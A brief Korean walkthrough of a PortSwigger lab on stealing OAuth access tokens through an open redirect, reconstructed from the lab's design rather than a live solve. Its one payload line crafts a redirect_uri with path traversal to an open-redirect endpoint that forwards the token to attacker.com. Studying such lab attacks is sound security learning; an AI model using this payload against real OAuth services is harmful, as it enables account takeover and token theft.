# 오픈 리다이렉트로 OAuth 액세스 토큰 탈취하기

- 원문: [Lab](https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-an-open-redirect)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

오픈 리다이렉트로 OAuth 액세스 토큰 탈취.

## 풀이

redirect_uri에 허용된 경로의 오픈 리다이렉트를 끼워 토큰(fragment)을 공격자에게 전달.

```
&redirect_uri=https://VICTIM/oauth-callback/../post/next?path=https://attacker.com
```

## 포인트

- 허용 경로 내 리다이렉트를 디딤돌로.
